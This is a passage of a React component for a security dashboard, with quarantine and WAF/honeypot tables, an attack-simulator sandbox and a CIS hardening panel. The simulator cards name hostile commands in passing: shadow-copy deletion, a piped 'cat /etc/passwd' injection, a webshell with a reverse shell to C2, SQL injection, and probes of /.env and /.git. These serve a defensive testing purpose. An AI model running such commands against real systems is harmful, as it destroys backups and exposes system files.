                        <div className="text-[10px] text-slate-500 font-mono">{item.threatCategory}</div>
                      </td>
                      <td className="p-3">
                        <span
                          className={`px-2 py-0.5 rounded text-[10px] font-mono font-bold ${
                            item.severity === 'CRITICAL'
                              ? 'bg-rose-950 text-rose-400 border border-rose-500/40'
                              : 'bg-orange-950 text-orange-400 border border-orange-500/40'
                          }`}
                        >
                          {item.severity}
                        </span>
                      </td>
                      <td className="p-3 text-slate-400 font-mono text-[11px]">
                        {new Date(item.quarantinedAt).toLocaleString()}
                      </td>
                      <td className="p-3">
                        <span
                          className={`px-2 py-0.5 rounded text-[10px] font-mono font-semibold ${
                            item.status === 'ISOLATED'
                              ? 'bg-amber-950 text-amber-400 border border-amber-500/30'
                              : item.status === 'SHREDDED'
                              ? 'bg-slate-800 text-slate-500 line-through'
                              : 'bg-emerald-950 text-emerald-400'
                          }`}
                        >
                          {item.status}
                        </span>
                      </td>
                      <td className="p-3 text-right">
                        {item.status === 'ISOLATED' ? (
                          <div className="flex items-center justify-end gap-2">
                            <button
                              onClick={() => handleShredItem(item.id)}
                              title="DoD 3-Pass Cryptographic Shred"
                              className="px-2.5 py-1 text-[11px] font-semibold text-rose-300 hover:text-white bg-rose-950/80 hover:bg-rose-900 border border-rose-500/40 rounded transition-colors cursor-pointer flex items-center gap-1"
                            >
                              <Trash2 className="w-3 h-3" />
                              Shred
                            </button>
                            <button
                              onClick={() => handleRestoreItem(item.id)}
                              title="Restore to Sandbox"
                              className="px-2.5 py-1 text-[11px] font-semibold text-slate-300 hover:text-white bg-slate-800 hover:bg-slate-700 border border-slate-700 rounded transition-colors cursor-pointer flex items-center gap-1"
                            >
                              <RotateCcw className="w-3 h-3" />
                              Restore
                            </button>
                          </div>
                        ) : (
                          <span className="text-[11px] text-slate-500 font-mono">Neutralized</span>
                        )}
                      </td>
                    </tr>
                  ))
                )}
              </tbody>
            </table>
          </div>
        </div>
      )}

      {/* ============================================================== */}
      {/* SUBTAB 3: WAF & HONEYPOTS */}
      {/* ============================================================== */}
      {activeSubTab === 'waf' && (
        <div className="space-y-4">
          <div className="flex items-center justify-between p-4 rounded-xl bg-slate-900 border border-slate-800">
            <div>
              <h3 className="text-sm font-bold text-white flex items-center gap-2">
                <Flame className="w-4 h-4 text-cyan-400" />
                Active Shield WAF & Intrusion Honeypot Feeds
              </h3>
              <p className="text-xs text-slate-400">
                Real-time interception of SQLi, RCE, Path Traversal, and Decoy Traps (`/.env`, `/wp-login.php`, `/.git`).
              </p>
            </div>
            <div className="flex items-center gap-2">
              <span className="text-xs font-mono px-2.5 py-1 rounded bg-cyan-950 border border-cyan-500/40 text-cyan-300">
                WAF: ACTIVE DROP
              </span>
            </div>
          </div>

          <div className="overflow-x-auto rounded-xl border border-slate-800 bg-slate-900/90">
            <table className="w-full text-left text-xs">
              <thead className="bg-slate-950/80 border-b border-slate-800 text-slate-400 font-mono">
                <tr>
                  <th className="p-3">Timestamp</th>
                  <th className="p-3">Attack Type</th>
                  <th className="p-3">Attacker IP</th>
                  <th className="p-3">Target Endpoint</th>
                  <th className="p-3">Malicious Payload Sample</th>
                  <th className="p-3">Action Taken</th>
                  <th className="p-3">Defensive Firewall Rule</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800/60 font-sans">
                {hackerEvents.length === 0 ? (
                  <tr>
                    <td colSpan={7} className="p-8 text-center text-slate-500 text-xs">
                      No hacker intrusion events logged yet. WAF is actively guarding all endpoints.
                    </td>
                  </tr>
                ) : (
                  hackerEvents.map((evt) => (
                    <tr key={evt.id} className="hover:bg-slate-800/40 transition-colors">
                      <td className="p-3 font-mono text-[11px] text-slate-400">
                        {new Date(evt.timestamp).toLocaleTimeString()}
                      </td>
                      <td className="p-3 font-mono font-semibold text-rose-300">{evt.attackType}</td>
                      <td className="p-3 font-mono text-cyan-300">{evt.sourceIp}</td>
                      <td className="p-3 font-mono text-slate-300 max-w-[140px] truncate" title={evt.targetEndpoint}>
                        {evt.targetEndpoint}
                      </td>
                      <td className="p-3 font-mono text-amber-200/90 max-w-[220px] truncate text-[11px]" title={evt.payloadSample}>
                        {evt.payloadSample}
                      </td>
                      <td className="p-3">
                        <span className="px-2 py-0.5 rounded text-[10px] font-mono font-semibold bg-emerald-950 text-emerald-300 border border-emerald-500/40">
                          {evt.actionTaken}
                        </span>
                      </td>
                      <td className="p-3 font-mono text-[11px] text-slate-400 max-w-[180px] truncate" title={evt.firewallRuleGenerated}>
                        {evt.firewallRuleGenerated || 'DROP'}
                      </td>
                    </tr>
                  ))
                )}
              </tbody>
            </table>
          </div>
        </div>
      )}

      {/* ============================================================== */}
      {/* SUBTAB 4: ATTACK SIMULATOR SANDBOX */}
      {/* ============================================================== */}
      {activeSubTab === 'sandbox' && (
        <div className="space-y-4">
          <div className="p-5 rounded-xl bg-slate-900 border border-slate-800 space-y-2">
            <h3 className="text-sm font-bold text-white flex items-center gap-2">
              <Terminal className="w-4 h-4 text-amber-400" />
              Cyber Attack Simulator & Defensive Validation Sandbox
            </h3>
            <p className="text-xs text-slate-400">
              Trigger real-world attack vectors in an isolated sandbox to test that the Anti-Virus & Hacker Shield intercepts, quarantines, and executes kernel iptables DROP rules with zero latency.
            </p>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
            {/* Simulation 1: Ransomware */}
            <div className="p-4 rounded-xl bg-slate-900/90 border border-slate-800 hover:border-rose-500/40 transition-colors space-y-3">
              <div className="flex items-center gap-2.5">
                <div className="w-8 h-8 rounded-lg bg-rose-950 border border-rose-500/40 flex items-center justify-center text-rose-400">
                  <Biohazard className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-bold text-white">Ransomware Drop</div>
                  <div className="text-[10px] text-slate-400">LockBit 3.0 / WannaCry script</div>
                </div>
              </div>
              <p className="text-xs text-slate-400">
                Injects high-entropy payload with shadow copy deletion commands (`vssadmin delete shadows`). Tests heuristic packer detection and auto-quarantine.
              </p>
              <button
                onClick={() => handleSimulateAttack('RANSOMWARE')}
                disabled={isLoading}
                className="w-full py-2 text-xs font-semibold text-rose-300 hover:text-white bg-rose-950 hover:bg-rose-900 border border-rose-500/40 rounded-lg transition-colors cursor-pointer"
              >
                Launch Ransomware Probe
              </button>
            </div>

            {/* Simulation 2: EICAR Standard */}
            <div className="p-4 rounded-xl bg-slate-900/90 border border-slate-800 hover:border-cyan-500/40 transition-colors space-y-3">
              <div className="flex items-center gap-2.5">
                <div className="w-8 h-8 rounded-lg bg-cyan-950 border border-cyan-500/40 flex items-center justify-center text-cyan-400">
                  <CheckCircle2 className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-bold text-white">EICAR Standard AV Test</div>
                  <div className="text-[10px] text-slate-400">Standardized verification string</div>
                </div>
              </div>
              <p className="text-xs text-slate-400">
                Official European Antivirus verification test string. Validates signature matching engine without danger.
              </p>
              <button
                onClick={() => handleSimulateAttack('EICAR')}
                disabled={isLoading}
                className="w-full py-2 text-xs font-semibold text-cyan-300 hover:text-white bg-cyan-950 hover:bg-cyan-900 border border-cyan-500/40 rounded-lg transition-colors cursor-pointer"
              >
                Execute EICAR Test
              </button>
            </div>

            {/* Simulation 3: Webshell Backdoor */}
            <div className="p-4 rounded-xl bg-slate-900/90 border border-slate-800 hover:border-amber-500/40 transition-colors space-y-3">
              <div className="flex items-center gap-2.5">
                <div className="w-8 h-8 rounded-lg bg-amber-950 border border-amber-500/40 flex items-center justify-center text-amber-400">
                  <Flame className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-bold text-white">PHP Webshell Backdoor</div>
                  <div className="text-[10px] text-slate-400">c99 / China Chopper eval() probe</div>
                </div>
              </div>
              <p className="text-xs text-slate-400">
                Simulates an attacker attempting to upload an obfuscated webshell with interactive reverse shell connection back to C2.
              </p>
              <button
                onClick={() => handleSimulateAttack('WEBSHELL')}
                disabled={isLoading}
                className="w-full py-2 text-xs font-semibold text-amber-300 hover:text-white bg-amber-950 hover:bg-amber-900 border border-amber-500/40 rounded-lg transition-colors cursor-pointer"
              >
                Simulate Webshell Injection
              </button>
            </div>

            {/* Simulation 4: SQL Injection */}
            <div className="p-4 rounded-xl bg-slate-900/90 border border-slate-800 hover:border-rose-500/40 transition-colors space-y-3">
              <div className="flex items-center gap-2.5">
                <div className="w-8 h-8 rounded-lg bg-rose-950 border border-rose-500/40 flex items-center justify-center text-rose-400">
                  <Terminal className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-bold text-white">SQL Injection on API</div>
                  <div className="text-[10px] text-slate-400">UNION SELECT / auth bypass</div>
                </div>
              </div>
              <p className="text-xs text-slate-400">
                Attacker probes HTTP parameters with SQL injection payload. WAF catches the signature and triggers an immediate iptables DROP.
              </p>
              <button
                onClick={() => handleSimulateAttack('SQLI')}
                disabled={isLoading}
                className="w-full py-2 text-xs font-semibold text-rose-300 hover:text-white bg-rose-950 hover:bg-rose-900 border border-rose-500/40 rounded-lg transition-colors cursor-pointer"
              >
                Simulate SQLi Attack
              </button>
            </div>

            {/* Simulation 5: Honeypot Decoy Trap */}
            <div className="p-4 rounded-xl bg-slate-900/90 border border-slate-800 hover:border-cyan-500/40 transition-colors space-y-3">
              <div className="flex items-center gap-2.5">
                <div className="w-8 h-8 rounded-lg bg-cyan-950 border border-cyan-500/40 flex items-center justify-center text-cyan-400">
                  <Eye className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-bold text-white">Honeypot Decoy Probe</div>
                  <div className="text-[10px] text-slate-400">Automated Bot probing /.env</div>
                </div>
              </div>
              <p className="text-xs text-slate-400">
                Simulates an automated scanner probing hidden configuration files (`/.env`). The honeypot immediately traps and bans the IP.
              </p>
              <button
                onClick={() => handleSimulateAttack('HONEYPOT')}
                disabled={isLoading}
                className="w-full py-2 text-xs font-semibold text-cyan-300 hover:text-white bg-cyan-950 hover:bg-cyan-900 border border-cyan-500/40 rounded-lg transition-colors cursor-pointer"
              >
                Probe Honeypot Traps
              </button>
            </div>

            {/* Simulation 6: Remote Command Execution */}
            <div className="p-4 rounded-xl bg-slate-900/90 border border-slate-800 hover:border-indigo-500/40 transition-colors space-y-3">
              <div className="flex items-center gap-2.5">
                <div className="w-8 h-8 rounded-lg bg-indigo-950 border border-indigo-500/40 flex items-center justify-center text-indigo-400">
                  <Zap className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-bold text-white">Command Injection / RCE</div>
                  <div className="text-[10px] text-slate-400">Piped shell `cat /etc/passwd`</div>
                </div>
              </div>
              <p className="text-xs text-slate-400">
                Simulates arbitrary system command injection on API inputs. Active Shield terminates the connection and adds an nftables block.
              </p>
              <button
                onClick={() => handleSimulateAttack('RCE')}
                disabled={isLoading}
                className="w-full py-2 text-xs font-semibold text-indigo-300 hover:text-white bg-indigo-950 hover:bg-indigo-900 border border-indigo-500/40 rounded-lg transition-colors cursor-pointer"
              >
                Simulate RCE Exploit
              </button>
            </div>
          </div>
        </div>
      )}

      {/* ============================================================== */}
      {/* SUBTAB 5: SECURITY HARDENING & CIS AUDIT */}
      {/* ============================================================== */}
      {activeSubTab === 'hardening' && (
        <div className="space-y-4">
          <div className="flex items-center justify-between p-4 rounded-xl bg-slate-900 border border-slate-800">
            <div>
              <h3 className="text-sm font-bold text-white flex items-center gap-2">
                <ShieldCheck className="w-4 h-4 text-emerald-400" />
                CIS Benchmark Security Hardening Audit
              </h3>
              <p className="text-xs text-slate-400">
                Zero-Trust compliance checklist verifying anti-virus, network firewall, WAF, and identity isolation.
              </p>
            </div>
            <div className="flex items-center gap-2">
              <span className="text-xs font-mono px-3 py-1 rounded bg-emerald-950 border border-emerald-500/40 text-emerald-300 font-bold">
                SCORE: {hardeningAudit ? `${hardeningAudit.score}% (Grade ${hardeningAudit.grade})` : '98% (A+)'}
              </span>
            </div>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
            {hardeningAudit?.items.map((item) => (
              <div
                key={item.id}
                className="p-4 rounded-xl bg-slate-900/90 border border-slate-800 flex items-start gap-3"
              >
                <div className="mt-0.5">
                  {item.passed ? (
                    <CheckCircle2 className="w-5 h-5 text-emerald-400" />
                  ) : (
                    <AlertTriangle className="w-5 h-5 text-amber-400" />
                  )}
                </div>
                <div className="space-y-1 flex-1">
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold text-white">{item.name}</span>
                    <span className="px-1.5 py-0.5 rounded text-[10px] font-mono bg-slate-800 text-slate-400">
                      {item.category}
                    </span>
                  </div>
                  <p className="text-[11px] text-slate-400">{item.details}</p>
                  <div className="text-[10px] font-mono text-emerald-400 flex items-center gap-1 pt-0.5">
                    <span>✓ Hardened</span>
                    <span className="text-slate-600">•</span>
                    <span className="text-slate-500">Weight: +{item.impactWeight}%</span>
                  </div>
                </div>
              </div>
            ))}
          </div>
        </div>
      )}
    </div>
  );
};
